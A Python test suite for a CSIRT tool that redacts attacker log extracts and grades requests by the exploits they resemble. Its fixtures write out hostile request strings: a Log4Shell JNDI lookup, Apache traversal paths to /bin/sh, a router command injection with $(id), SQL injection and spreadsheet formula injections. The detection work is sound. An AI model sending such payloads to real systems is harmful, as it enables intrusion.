#!/usr/bin/env -S python3 -X pycache_prefix=/dev/null/looking-glass-no-pycache
# SPDX-License-Identifier: AGPL-3.0-only
# SPDX-FileCopyrightText: the Looking Glass contributors
"""Addresses made ready for a report to another CSIRT (visitor_report.py), on made-up lines.
1 only the addresses handed over: no line, address or count of another visitor in any file
2 what is taken out: names of our people however they are written, e-mail and other addresses, what followed "?" on our page
3 the caps: each at its bound, of one address alone, and said in both files; lines after a sign-in wait for a release
4 the exploits its requests resemble: a hit and ordinary lines for each pattern, from a line as Caddy writes it; hostile lines within a time; three grades, the line, the answer, whether the program is part of Looking Glass, the library's record
5 ATT&CK: counts and lines; the analyst decides on each one
6 the address itself: what our reports say, and what they cannot know is never "clean"
7 management: no address in any text or field, however it is written; the finding's own have their number
8 the files: formula-safe, plain ASCII, the sums hold, the ZIP holds four files and is the same twice
9 one attack: a part for each receiver, numbered by the first event, a suffix that tells of nobody else
10 the guard: what a receiver may not read is found in every writing; their own is left alone
KEPT_APART: whether what followed the "?" goes through activity_payload.py, its writing and its reading, or is set by hand.
No server, no database, no real log.
Run: .venv/bin/python -B tests/check_visitor_report.py"""
import collections
import csv
import hashlib
import importlib.util
import io
import json
import os
import sys
import tempfile
import time
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
os.environ.setdefault("LG_QUIET", "1")
import csvsafe  # noqa: E402
import visitor_report as R  # noqa: E402
import visitors as V  # noqa: E402

checks, fails = 0, []
Event = collections.namedtuple("Event", "t ip method path status ms size ua tls query")      # visitors.Event, as the plan gives it
NOW, DAY = 1798500000.0, 86400
ONE, TWO, OTHER, SIX = "192.0.2.10", "198.51.100.20", "203.0.113.30", "2001:db8:1:2::5"
SIX_KEY = "2001:db8:1:2::/64"
NAMES = ["example-person", "Ex Ample", "séance", "portal.example.org"]
PAGES = {"/": "/", "/login": "/login", "/advisory/12": "/advisory/<fid>"}
CLEAN = R.Cleaner(NAMES)


def ok(label, cond, info=""):
    global checks
    checks += 1
    if not cond:
        fails.append(label)
    print(f"  {'ok  ' if cond else 'FAIL'} {label}" + (f"  [{str(info)[:500]}]" if info != "" and not cond else ""), flush=True)


# made by hand, its query too: not how a line of the log arrives (caddy)
def ask(path, t=NOW, ip=ONE, status=404, query="", method="GET", ua=""):
    return Event(t, ip, method, path, status, 5, 100, ua, "", query)


KEPT_APART = True      # True as soon as activity_payload.py is in the tree: a row below fails when that is forgotten


def caddy(uri, method="GET", ua="made-up/1", query="", t=NOW, took=0.005):
    """The event of a line as Caddy writes it (deploy/caddy_front.sh): without what followed the "?". query: that part, added as KEPT_APART says."""
    if query and KEPT_APART:
        return followed(uri, method, ua, query)
    raw = {"level": "info", "ts": t, "logger": "http.log.access.log0", "msg": "handled request", "request": {"remote_ip": ONE, "remote_port": "5", "method": method, "host": "lg.example", "uri": uri},
           "duration": took, "size": 100, "status": 200 if uri in PAGES else 404, "ua": ua, "tls_version": "tls1.3"}
    e = V.event(json.dumps(raw).encode())
    return e._replace(query=V.plain(query, V.KEPT)) if query else e      # by hand, cut as activity_payload.py cuts it


def followed(uri, method, ua, *queries):
    """The same through Looking Glass's own hands: the request is answered "no such page", activity_payload.py writes what followed the "?" and
    finds it again for the line. With several queries: as many requests for that page at one moment, the first one's event."""
    import activity_payload
    from flask import Flask, g
    app = Flask(__name__)
    with tempfile.TemporaryDirectory(prefix="lg-test-followed-") as folder:
        store = activity_payload.install(app, {"visitors": V.Visitors(PAGES.__contains__, folder=folder), "came": lambda _environ: True, "public_demo": lambda: False, "data_dir": folder, "serving": False})

        @app.before_request
        def nobody():
            g.user = None
        began = time.time()
        for query in queries:
            app.test_client().open(uri, method=method, query_string=query, environ_overrides={"REMOTE_ADDR": ONE, "RAW_URI": f"{uri}?{query}"})
        ended = time.time()
        es = [caddy(uri, method, ua, t=ended + n / 1e6, took=ended - began) for n in range(len(queries))]
        return store.join({ONE: es}, ended)["by"][ONE][0]


# one for each of R.TRIES, in its order: (the request, how sure), then requests that are not that exploit
PATTERNS = (
    ("CVE-2021-44228", R.MATCHES, {"uri": "/", "ua": "${jndi:ldap://203.0.113.9/a}"}, ({"uri": "/", "ua": "made-up jndi:ldap reader"}, {"uri": "/", "ua": "/_ignition/execute-solution"})),
    # made up: whether such a line ever reaches the log is not tried
    ("CVE-2021-42013", R.MATCHES, {"uri": "/cgi-bin/%%32%65%%32%65/bin/sh"}, ({"uri": "/icons/small/back.gif"}, {"uri": "/icons/%25%2532%2565/x"})),
    ("CVE-2021-41773", R.MATCHES, {"uri": "/cgi-bin/.%2e/.%2e/bin/sh"}, ({"uri": "/cgi-bin/status"}, {"uri": "/cgi-bin/%2e./bin/sh"}, {"uri": "/cgi-bin/%252e%252e/bin/sh"})),
    ("CVE-2020-25213", R.LOOKS, {"uri": "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php", "method": "POST"}, ({"uri": "/wp-content/plugins/wp-file-manager/readme.txt"},)),
    ("CVE-2017-9841", R.LOOKS, {"uri": "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "method": "POST"}, ({"uri": "/vendor/phpunit/phpunit/composer.json"},)),
    ("CVE-2021-3129", R.LOOKS, {"uri": "/_ignition/execute-solution", "method": "POST"}, ({"uri": "/_ignition/health-check"},)),
    ("CVE-2022-22947", R.LOOKS, {"uri": "/actuator/gateway/routes/example", "method": "POST"},
     ({"uri": "/actuator/gateway/routes"}, {"uri": "/actuator/gateway/routes", "method": "POST"}, {"uri": "/actuator/gateway/routes/", "method": "POST"}, {"uri": "/actuator/gateway/routes/example"})),
    ("CVE-2021-26855", R.LOOKS, {"uri": "/owa/auth/x.js"}, ({"uri": "/owa/auth/logon.aspx"},)),
    ("CVE-2020-3452", R.MATCHES, {"uri": "/+CSCOT+/translation-table", "query": "type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../"},
     ({"uri": "/+CSCOT+/translation-table"}, {"uri": "/+CSCOT+/translation-table", "query": "type=mst&textdomain=AnyConnect"})),
    ("CVE-2023-1389", R.MATCHES, {"uri": "/cgi-bin/luci/;stok=/locale", "query": "form=country&operation=write&country=$(id)"},
     ({"uri": "/cgi-bin/luci/"}, {"uri": "/cgi-bin/luci/;stok=/locale", "query": "form=lang&country=$(id)"})),
)


def hello(reason, t=NOW, ip=ONE):
    return Event(t, ip, "", reason, 0, None, None, "", "", "")


def kind(e):
    return "tls" if not e.status else "page" if e.path in PAGES else "missing"


def tls_class(reason):
    return ("clear", "") if "TLS handshake" in reason else ("harmless", "")


def rows(events, *hosts):
    return R.rows(events, hosts or (ONE,), lambda p: PAGES.get(p, ""), kind, tls_class)


def made(events, *hosts, **kw):
    return R.extract(rows(events, *hosts), CLEAN, **kw)


def texts(found):
    return R.csv_file(found).decode("utf-8-sig") + R.txt_file(found).decode("ascii")


def first(event):
    return rows([event])[ONE][0]


def one_only():
    print("\n1. Only the addresses handed over")
    events = [ask("/.env"), ask("/secret-of-another", ip=OTHER), ask("/wp-login.php", ip=TWO), ask("/six", ip=SIX), ask("/six-too", ip="2001:db8:1:3::5")]
    both = texts(made(events))
    ok("one address: nothing of the others in either file", "/.env" in both and not any(x in both for x in (OTHER, TWO, "secret-of-another", "wp-login", "six")), both)
    both = texts(made(events, ONE, TWO))
    ok("two addresses: each with its own column value, the third stays out", all(f'"{ip}"' in both for ip in (ONE, TWO)) and OTHER not in both, both)
    both = texts(made(events, SIX_KEY))
    ok("IPv6: the /64 that LG Activity counts as one, not the next one", SIX in both and "six-too" not in both, both)
    ok("an address without a line gives an empty extract, no error", made(events, "192.0.2.99")["192.0.2.99"]["lines"] == [])


def taken_out():
    print("\n2. What is taken out")
    for label, text in (("a name", "/home/example-person/.ssh"), ("in capitals", "/EXAMPLE-PERSON"), ("next to a sign", "/~example-person_old"),
                        ("behind percent signs", "/%65xample-person/x"), ("behind two layers of them", "/%2565xample-person"), ("a full name", "/Ex%20Ample/cv.pdf"),
                        ("a name with an accent, as the log holds it", "/s<U+00E9>ance"), ("the same behind percent signs", "/s%C3%A9ance"),
                        ("an e-mail address", "/u/somebody@example.net"), ("the same behind a percent sign", "/u/somebody%40example.net"),
                        ("another address", f"/{OTHER}/x"), ("another address with a port", f"read tcp {OTHER}:443"), ("another IPv6 address", "/[2001:db8:9::1]:443/"),
                        ("this installation's own name", "no certificate available for 'portal.example.org'")):
        out = CLEAN.clean(text, ONE)
        ok(f"{label} goes", R.TAKEN in out and not any(x in out.lower() for x in ("xample-person", "ample/", "ance", "somebody", OTHER, "db8", "portal")), out)
        ok(f"{label}: cleaning again changes nothing", CLEAN.clean(out, ONE) == out, out)
    ok("the address of the report stays", CLEAN.clean(f"/{ONE}/x", ONE) == f"/{ONE}/x" and CLEAN.clean(SIX, SIX_KEY) == SIX)
    ok("other words, times and versions stay", CLEAN.clean("/examples/person/10:20:30/v1.2.3", ONE) == "/examples/person/10:20:30/v1.2.3")
    ok("a name that is part of our mark does not break it", R.Cleaner(["taken"]).clean(f"/{R.TAKEN}/taken", ONE) == f"/{R.TAKEN}/{R.TAKEN}")
    ok("no names at all: the rest is still taken out", R.Cleaner([]).clean(f"/{OTHER}", ONE) == f"/{R.TAKEN}")
    page, foreign = made([ask("/advisory/12", status=302, query="code=abc"), ask("/x.php", t=NOW + 1, query="q=abc")])[ONE]["lines"]
    ok("our page: its pattern, and nothing of what followed the question mark", page[4:6] == ["/advisory/<fid>", R.TAKEN], page)
    ok("not our page: what followed it stays", foreign[4:6] == ["/x.php", "q=abc"], foreign)
    hidden, guard, numbers = TWO, R.Guard([ONE], (), ()), R.Numbers([ONE])
    for n in range(1, 5):
        hidden = hidden.replace("%", "%25") if n > 1 else hidden.replace(".", "%2E")
        path, query = f"/x/{hidden}/y", f"a=1&at={hidden}"
        kept = made([ask(path, query=query)])[ONE]["lines"][0]
        ok(f"an address under {n} turn{'s' if n > 1 else ''} of percent signs, in a path and behind a \"?\": the text guard takes it out", kept[4:6] == [f"/x/{R.TAKEN}/y", R.TAKEN], kept)
        ok(f"{n}: so do a receiver's guard and management's numbers", [f(x) for f in (guard.whole, numbers.text) for x in (path, query)] == [R.TAKEN] * 4)
    between = "a=198%2E51%2E100%2E2%2530%2530%2530"
    ok("an address that is one only between the first and the last turn", R.turns(between)[1:] == ["a=198.51.100.2%30%30%30", "a=198.51.100.2000"] and [f(between) for f in (guard.whole, numbers.text)] == [R.TAKEN] * 2
       and CLEAN.clean(between, ONE) == R.TAKEN)
    deep = ["a=%" + "25" * n + "41" for n in (R.TURNS - 1, R.TURNS)]
    ok("as many turns as are looked through: it stays; one more: it goes whole", [[f(x) for x in deep] for f in (guard.whole, numbers.text, lambda x: CLEAN.clean(x, ONE))] == [[deep[0], R.TAKEN]] * 3, deep)
    ok("a text with percent signs that hides nothing stays as it was sent", R.Cleaner(()).clean("a=%2525%24(id)&b=100%", ONE) == "a=%2525%24(id)&b=100%")
    late = R.for_receiver(made([ask("/newcomer/x")]), [ONE], R.Cleaner(["newcomer"]), R.Guard([ONE], (), ()))
    ok("a name that came after the lines were kept goes when the file is made", late[ONE]["lines"][0][4] == f"/{R.TAKEN}/x", late)


def caps():
    print("\n3. The caps")
    many = [ask(f"/p{n}", t=NOW + n) for n in range(R.LINES + 3)]
    exact, over = made(many[:R.LINES])[ONE], made(many)[ONE]
    ok("as many lines as fit: all, and nothing said", len(exact["lines"]) == R.LINES and not exact["gaps"])
    ok("three more: three left out in the middle, the first and the last stay", len(over["lines"]) == R.LINES and over["gaps"][0][0] == 3
       and over["lines"][0][4] == "/p0" and over["lines"][-1][4] == f"/p{R.LINES + 2}", over["gaps"])
    both = texts({ONE: over})
    ok("both files say how many and between when", both.count(f"3 of {R.LINES + 3:,} lines left out, between ") == 2)
    ok("the room is a cap too", R.ends(["x" * 10] * 10, 100, 60) == (3, 8), R.ends(["x" * 10] * 10, 100, 60))
    two = made([*many, *(e._replace(ip=TWO) for e in many)], ONE, TWO)
    ok("each address has the cap for itself: another one changes nothing, so it tells of none", two[ONE] == over and len(two[TWO]["lines"]) == R.LINES)
    events = [ask("/.env"), ask("/login", t=NOW + 7200, status=302, method="POST"), ask("/advisory/12", t=NOW + 7220, status=200)]
    kept = made(events, signed_in={ONE: NOW + 7200})
    ok("from a sign-in on its lines are held back, and both files say so", [x[4] for x in kept[ONE]["lines"]] == ["/.env"] and texts(kept).count("2 of 3 lines are not in this file") == 2, kept)
    ok("how many, and how long before the sign-in the last other line came", (kept[ONE]["held"]["n"], kept[ONE]["held"]["hours"]) == (2, 2.0), kept[ONE]["held"])
    free = {ONE: R.released(kept[ONE])}
    ok("released: exactly these lines come", [x[4] for x in free[ONE]["lines"]] == ["/.env", "/login", "/advisory/<fid>"] and "not in this file" not in texts(free), free)
    passed_on = R.for_receiver(kept, [ONE], CLEAN, R.Guard([ONE], (), ()))
    ok("what is held back does not go along, only its number", passed_on[ONE]["held"] == {"n": 2}, passed_on)
    long = made([ask("/" + "a" * 5000)])[ONE]["lines"][0][4]
    ok("a long text is cut", len(long) == R.TEXT + 3, len(long))
    ok("a text that the reader of the log had cut says so too", R.plain("a" * R.TEXT + R.CUT) == "a" * R.TEXT + "..." and R.plain("ab" + R.CUT) == "ab...")


def hostile():
    """Each line is as long as a line can be, and full of the beginnings of what the patterns look for."""
    cisco, luci = "/+CSCOT+/translation-table?", "/cgi-bin/luci/;stok=/locale?"
    long = [caddy("/+CSCOT+/translation-table", query=("&name=" * 9000)[:8000]), caddy("/+CSCOT+/translation-table", query=(cisco + "&name=" * 5) * 150),
            caddy("/cgi-bin/luci/;stok=/locale", query=("&country=" * 9000)[:8000]), caddy("/cgi-bin/luci/;stok=/locale", query=(luci + "form=country&country=") * 150),
            caddy((cisco.replace("?", "%3F") + "%26name=" * 9) * 100), caddy("/cgi-bin/" * 1500), caddy("/icons/" + "%" * 12000), caddy("/union" + "/*" * 6000), caddy("/", ua="${jndi" * 2000)]
    ok("path, query and program are cut before the patterns read them", all(len(e.path) <= V.KEPT + 1 and len(e.query) <= V.KEPT + 1 and len(e.ua) <= V.TEXT_MAX + 1 for e in long),
       [(len(e.path), len(e.query), len(e.ua)) for e in long])
    began = time.process_time()
    for e in long:
        rows([e] * 200)
    took = time.process_time() - began
    ok(f"{200 * len(long):,} hostile lines within 5 seconds", took < 5, f"{took:.2f} s")
    layers = "%" + "25" * (R.TURNS - 1)
    bad = [(x * V.KEPT)[:V.KEPT] for x in (layers + "2E", "198.51.100." + layers + "2E", "2001:db8:" + layers + "3A", "1-2-3-" + layers + "2D", "%25", "%" + "25" * V.KEPT)]
    guard, numbers = R.Guard([ONE], ("Example Net",), ("Sample Net",)), R.Numbers([ONE])
    began = time.process_time()
    for n in range(50):
        for x in bad:
            for look in (lambda s: CLEAN.clean(s, ONE), guard.whole, numbers.text):
                look(f"{n}{x}")
    took = time.process_time() - began
    ok(f"{50 * len(bad)} texts full of percent signs through both guards and the numbers within 5 seconds", took < 5, f"{took:.2f} s")


def grades():
    print("\n4. The exploits its requests resemble")
    ok("KEPT_APART is set as the tree is", KEPT_APART == bool(importlib.util.find_spec("activity_payload")))
    how = "through activity_payload.py" if KEPT_APART else "the part after the ? set by hand"
    if KEPT_APART:
        alone, two = (made([followed("/x.php", "GET", "made-up/1", *qs)])[ONE]["lines"][0][5] for qs in (("a=1",), ("a=1", "a=2")))
        ok("one request: what followed is in the line that leaves; two at one moment: in neither, never a guess", (alone, two) == ("a=1", ""), (alone, two))
    ok("every pattern has its rows", [x[0] for x in PATTERNS] == [x.cve for x in R.TRIES])
    for cve, grade, hit, others in PATTERNS:
        r = first(caddy(**hit))
        ok(f"{cve}: {grade}{f', {how}' if 'query' in hit else ''}", (r.cve, r.grade, r.technique) == (cve, grade, R.EXPLOIT), r)
        for other in others:
            r = first(caddy(**other))
            ok(f"{cve}: not {other}", not r.cve and r.grade in ("", R.UNTOLD), r)
    for path in ("/actuator/gateway/routes", "/+CSCOT+/translation-table"):
        ok(f"{path} alone: a search for files", (first(caddy(path)).words, first(caddy(path)).technique) == ("a search for files of other systems", R.SEARCH))
    for uri in ("/cgi-bin/luci/;stok=/locale", "/cgi-bin/luci;stok=/locale"):
        ok(f"{uri}, nothing known of what followed: a likeness", (first(caddy(uri)).cve, first(caddy(uri)).grade) == ("CVE-2023-1389", R.LOOKS))
    hostile()
    ok("no words say more than a likeness", all(x.words.startswith(("resembles a try at ", "a check for ")) for x in R.TRIES))
    for label, event, cve, grade in (
            ("payload in the text: matches", ask("/x", query="a=${jndi:ldap://203.0.113.9/a}"), "CVE-2021-44228", R.MATCHES),
            ("the same behind percent signs: matches", ask("/%24%7Bjndi:ldap://x%7D"), "CVE-2021-44228", R.MATCHES),
            ("the payload is in the path itself: matches", ask("/cgi-bin/.%2e/.%2e/bin/sh"), "CVE-2021-41773", R.MATCHES),
            ("its follower is told apart", ask("/cgi-bin/%%32%65%%32%65/bin/sh"), "CVE-2021-42013", R.MATCHES),
            ("path and parameter: matches", ask("/cgi-bin/luci/;stok=/locale", query="form=country&country=$(id)"), "CVE-2023-1389", R.MATCHES),
            ("the same path alone: looks like it", ask("/cgi-bin/luci/;stok=/locale"), "CVE-2023-1389", R.LOOKS),
            ("the form without the payload: looks like it", ask("/cgi-bin/luci/;stok=/locale", query="form=country&country=en"), "CVE-2023-1389", R.LOOKS),
            ("the payload is sent in a body: never more than looks like it", ask("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", method="POST"), "CVE-2017-9841", R.LOOKS),
            ("an attack of no one weakness: cannot be told", ask("/x", query="id=1+union+select+1"), "", R.UNTOLD),
            ("a search for files: no weakness", ask("/.env"), "", ""), ("an ordinary page: nothing", ask("/login", status=200), "", "")):
        r = first(event)
        ok(label, (r.cve, r.grade) == (cve, grade), r)
    rs = rows([ask("/_ignition/execute-solution"), ask("/cgi-bin/luci/;stok=/locale", t=NOW + 1), ask("/cgi-bin/luci/;stok=/locale", t=NOW + 2, query="form=country&country=$(id)")])[ONE]
    out = R.tried(rs, CLEAN, ONE, {"CVE-2023-1389": "What the library\n holds."}.get)
    ok("the best evidence first, with its own line and what we answered", out[0]["cve"] == "CVE-2023-1389" and out[0]["n"] == 2
       and out[0]["example"] == "GET /cgi-bin/luci/;stok=/locale?form=country&country=$(id)" and out[0]["answered"] == R.result(404), out)
    ok("the library's record; none is empty, not an error", [x["record"] for x in out] == ["What the library holds.", ""], out)
    ok("the program is not part of Looking Glass", all(x["here"] is False for x in out))
    line = R.tried(rows([caddy("/", ua="${jndi:ldap://203.0.113.9/a}")])[ONE], CLEAN, ONE)[0]
    ok("in the name of the program: the example shows it, without the other address", line["example"] == f"GET / (User-Agent: ${{jndi:ldap://{R.TAKEN}/a}})" and line["grade"] == R.MATCHES, line)
    ok("the note says it did not show that it worked, nor the address's own weakness", "does not show that it worked" in R.TRIED_NOTE and "nor that the address has" in R.TRIED_NOTE)


def attack():
    print("\n5. ATT&CK")
    rs = rows([ask("/.env"), ask("/.env", t=NOW + 5), ask("/_ignition/execute-solution"), hello("first record does not look like a TLS handshake"), hello("EOF")])[ONE]
    got = {x["id"]: (x["n"], len(x["lines"])) for x in R.techniques(rs)}
    ok("each technique with its count and its lines", got == {R.SEARCH: (2, 2), R.EXPLOIT: (1, 1), R.SCAN: (1, 1)}, got)

    def of(*tries):
        return [x["id"] for x in R.techniques([], [(NOW + n, fine, who) for n, (fine, who) in enumerate(tries)])]
    ok("two failed sign-ins are nobody's attack, three are", of((False, "a"), (False, "a")) == [] and of(*[(False, "a")] * 3) == [R.PASSWORDS])
    ok("several accounts, and names nobody has", of((False, "a"), (False, "b"), (False, "")) == [R.SPRAY] and of(*[(False, "")] * 3) == [R.FORCE])
    few, many = ([ask(f"/nothing{n}") for n in range(V.MISSING - less)] for less in (1, 0))
    ok("guessing at pages: from the same number on as elsewhere", not R.techniques(rows(few)[ONE]) and R.techniques(rows(many)[ONE])[0]["n"] == V.MISSING)
    ids = ["T1190", "CVE-2021-3129"]
    ok("the analyst decides on each", R.settled(ids, {"T1190": "confirm", "CVE-2021-3129": "remove"}) == (["T1190"], ""))
    for label, choice in (("one is missing", {"T1190": "confirm"}), ("one that is not there", {**dict.fromkeys(ids, "confirm"), "T1078": "confirm"}),
                          ("another word", dict.fromkeys(ids, "maybe")), ("no choices", None)):
        ok(f"refused: {label}", R.settled(ids, choice)[0] is None and R.settled(ids, choice)[1])


def itself():
    print("\n6. The address itself")
    def report(kind_, n=2):
        return {"kind": kind_, "report": "Example report", "first": "2026-12-20", "last": "2026-12-27", "n": n}
    rs = rows([ask("/x")])[ONE]
    out, inside, broken = R.passive(rs, [], False), R.passive(rs, [], True), R.passive(rs, None, True)
    ok("outside our constituency: our reports do not cover it", out["said"] == R.OUTSIDE and out["compromised"]["verdict"] == "Inconclusive", out)
    ok("inside it without a record: not called clean", inside["said"] == R.NOTHING and "does not show that it is clean" in inside["said"])
    ok("reports that cannot be read are not taken for none", broken["said"] == R.UNKNOWN)
    sick, weak = R.passive(rs, [report("infected")], True), R.passive(rs, [report("vulnerable")], True)
    ok("infected: likely enough, with report, count and days", sick["compromised"]["verdict"] == "Likely: notify the owner"
       and sick["compromised"]["reasons"] == ["Example report: infected, 2 records, 2026-12-20 to 2026-12-27"], sick)
    ok("a vulnerable service says vulnerable, not compromised", weak["vulnerable"]["verdict"] == "Our reports say so" and weak["compromised"]["verdict"] == "Inconclusive", weak)
    tried = rows([ask("/_ignition/execute-solution"), ask("/actuator/gateway/routes/x", t=NOW + 1, method="POST")])[ONE]
    alone, two = R.passive(tried, [], False), R.passive(tried, [], False, others=4)
    ok("one weak sign: cannot be told; two: possible, never more", alone["compromised"]["verdict"] == "Inconclusive" and two["compromised"]["verdict"] == "Possible", two)
    ok("what it tried never makes it vulnerable", two["vulnerable"] == {"verdict": "Inconclusive", "reasons": []})
    beat = rows([ask("/x", t=NOW + 60 * n) for n in range(R.BEAT_LINES)])[ONE]
    ok("a steady beat is seen from ten lines on", any("steady beat" in x for x in R.passive(beat, [], False)["compromised"]["reasons"])
       and not R.passive(beat[:-1], [], False)["compromised"]["reasons"])


def numbers():
    print("\n7. What management gets")
    order = [TWO, ONE, SIX_KEY]                                  # not the order of the addresses
    n = R.Numbers(order)
    said = {"a": [f"seen from {ONE}, then {OTHER}", TWO], "b": {ONE: f"/{TWO}/x"}, "c": f"[{SIX}]:443 and {SIX_KEY}", "d": f"::ffff:{ONE}", "e": 7, "f": None}
    out = n.of(said)
    ok("the finding's own by number, in the frozen order; any other is another host", out["a"] == ["seen from Host 2, then another host", "Host 1"], out)
    ok("the names of fields too", out["b"] == {"Host 2": "/Host 1/x"}, out)
    ok("IPv6: an address and its /64 have the number of the /64; IPv4 written as IPv6 too", out["c"] == "[Host 3]:443 and Host 3" and out["d"] == "Host 2", out)
    ok("what is no text stays", out["e"] == 7 and out["f"] is None)
    ok("times, dates and codes stay", n.of("2026-12-28 10:20:30 UTC, LG-T-F674AC82-AS64496") == "2026-12-28 10:20:30 UTC, LG-T-F674AC82-AS64496")
    for label, text in (("dashes", "192-0-2-10.example.net"), ("percent signs", "/192%2E0%2E2%2E10/"), ("two layers of them", "/192%252E0%252E2%252E10/"), ("brackets", "192[.]0[.]2[.]10"),
                        ("words in brackets", "192[dot]0[dot]2[dot]10"), ("other digits", "\uff11\uff19\uff12" ".0.2.10"), ("a sign nobody sees", "192.0.\u200b2.10"),
                        ("an IPv6 address behind percent signs", "/2001%3Adb8%3A9%3A%3A1/")):
        got = R.seen_through(n.of(text))
        ok(f"no address behind {label}", not any(x in got for x in ("192.0.2.10", "192-0-2-10", "%2E", "%252E", "db8")), got)
    for text, want in (("  192 [ . ]\t0\n( DOT ) 2 {.}   10  ", "192.0.2.10"), ("a [:]  [.] b", "a:.b"), ("[.]", "."), ("a [ b ]  c", "a [ b ] c"), (" \n ", ""), ("a [  .", "a [ .")):
        ok(f"as a reader takes it: {text!r}", R.seen_through(text) == want, R.seen_through(text))
    at = time.perf_counter()
    R.seen_through("a" + " \t" * 100_000 + "b")
    ok("200,000 blanks in a row are read at once", time.perf_counter() - at < 5, time.perf_counter() - at)


def the_files():
    print("\n8. The files")
    hostile = ['=HYPERLINK("http://example.invalid","x")', "@SUM(1)", "+1+1", "-2+3", "a;=1+1"]
    found = made([*[ask(x, t=NOW + n, method=x[:9], ua=x) for n, x in enumerate(hostile)], ask("/\x1b[31m\u202egnp.exe\r\n# forged", t=NOW + 9), hello("EOF", t=NOW + 10)])
    named = R.files("LG-T-F674AC82-BR", b"%PDF-made-up", found)
    data = dict(named)
    cells = [c for row in csv.reader(io.StringIO(data["LG-T-F674AC82-BR_log_extract.csv"].decode("utf-8-sig"), newline="")) for c in row]
    ok("no cell a spreadsheet would run", not [c for c in cells if c[:1] in csvsafe.TRIGGERS and not c.lstrip("+-").isdigit()], cells)
    txt = data["LG-T-F674AC82-BR_log_extract.txt"]
    ok("the text file: printable ASCII and line ends only", all(32 <= b < 127 or b == 10 for b in txt))
    body = [x for x in txt.decode("ascii").splitlines() if not x.startswith("# ")]
    ok("one JSON object for each line, and none forged", len(body) == 7 and all(isinstance(json.loads(x), dict) for x in body), body)
    ok("four files, in this order", [n for n, _b in named] == [f"LG-T-F674AC82-BR_{x}" for x in ("report.pdf", "log_extract.csv", "log_extract.txt")] + ["SHA256SUMS"])
    sums = dict(reversed(x.split("  ")) for x in data["SHA256SUMS"].decode("ascii").splitlines())
    ok("the sums are those of the files", sums == {n: hashlib.sha256(b).hexdigest() for n, b in named[:3]}, sums)
    packed = R.pack(named, NOW)
    with zipfile.ZipFile(io.BytesIO(packed)) as z:
        ok("the ZIP gives back the same files", {n: z.read(n) for n in z.namelist()} == data and z.testzip() is None)
    ok("made twice it is the same", packed == R.pack(R.files("LG-T-F674AC82-BR", b"%PDF-made-up", found), NOW))


def several():
    print("\n9. One attack, a part for each receiver")
    P = R.Place
    br, de = ("BR", "Exampleland"), ("DE", "Samplia")
    places = {"203.0.113.9": P("64497", "Example Hosting", *br, False), "203.0.113.2": P("64498", "Sample Net", *br, False), ONE: P("64499", "Made Up", *de, False),
              TWO: P("64496", "Home Net", *de, True), SIX_KEY: P("64500", "Far Net", "", "", False), "192.0.2.77": P("", "", "", "", False), "192.0.2.76": P("", "", "", "", False)}
    first = {"203.0.113.9": 10, "203.0.113.2": 20, ONE: 5, TWO: 6, SIX_KEY: 7, "192.0.2.77": 8, "192.0.2.76": 8}
    got = R.receivers(places, first)
    ok("a country, a constituent, a network of unknown country, and each address without a network alone", [(x["kind"], x["hosts"]) for x in got] == [
        ("country", ["203.0.113.9", "203.0.113.2"]), ("country", [ONE]), ("constituent", [TWO]), ("network", [SIX_KEY]), ("network", ["192.0.2.77"]), ("network", ["192.0.2.76"])], got)
    ok("most hosts first, then the first event seen, never the address: the later address came first", got[0]["hosts"] == sorted(got[0]["hosts"], reverse=True))
    ok("the country, else the AS number", (R.suffix("country", places[ONE], "X1"), R.suffix("constituent", places[TWO], "X1")) == ("DE", "AS64496"))
    ok("the same AS twice: two suffixes", R.suffix("network", places[TWO], "X1", {"AS64496"}) == "AS64496-DE" and R.suffix("network", places[SIX_KEY], "X1", {"AS64500"}) == "AS64500-X")
    ok("no network: the chance text it is given, nothing made from the address", R.suffix("network", places["192.0.2.77"], "X1") == "X1")
    ok("the network's name with its number in brackets", [R.organisation(P(a, o, "", "", False)) for a, o in (("64497", "Example Hosting"), ("64497", ""), ("", ""))]
       == ["Example Hosting (AS64497)", "AS64497", "Unknown"])


def guarded():
    print("\n10. What a receiver may not read")
    guard = R.Guard([ONE, SIX_KEY], {"National CSIRT, Samplia", "Samplia", "Made Up"}, {"National CSIRT, Exampleland", "Exampleland", "Example Hosting", "AS64497", "Ample"})
    for label, text in (("another address", f"also {TWO}"), ("in brackets", "198[.]51[.]100[.]20"), ("with bold marks inside", "198.51.**100**.20"), ("in wide digits", "\uff11\uff19\uff18" ".51.100.20"),
                        ("a range that holds more than theirs", "192.0.2.0/24"), ("another IPv6 network", "2001:db8:9::/64"), ("a country", "hosts in EXAMPLELAND too"),
                        ("a network's name over two lines", "Example\nHosting"), ("its number", "see as64497"), ("another receiver", "sent to National CSIRT, Exampleland")):
        ok(f"found: {label}", guard.found(text), text)
    for label, text in (("their own address", f"{ONE}, {SIX} and {SIX_KEY}"), ("their own name", "National CSIRT, Samplia"), ("a word that only holds a name", "a sample of examples"),
                        ("a time and a version", "10:20:30, v1.2.3")):
        ok(f"left alone: {label}", not guard.found(text), guard.found(text))
    found = made([ask("/Exampleland/x"), ask("/ok", t=NOW + 1, ua="Example%20Hosting"), ask("/.env", t=NOW + 2, ip=TWO)], ONE, TWO)
    out = R.for_receiver(found, [ONE], CLEAN, guard)
    ok("their own lines alone; a stranger's text that names another receiver is taken out, and stops nothing", list(out) == [ONE] and [x[4] for x in out[ONE]["lines"]] == [R.TAKEN, "/ok"]
       and out[ONE]["lines"][1][8] == R.TAKEN, out)


for part in (one_only, taken_out, caps, grades, attack, itself, numbers, the_files, several, guarded):
    part()
print(f"\n{checks - len(fails)}/{checks} passed" + (f"; FAILED: {fails}" if fails else ""))
sys.exit(1 if fails else 0)
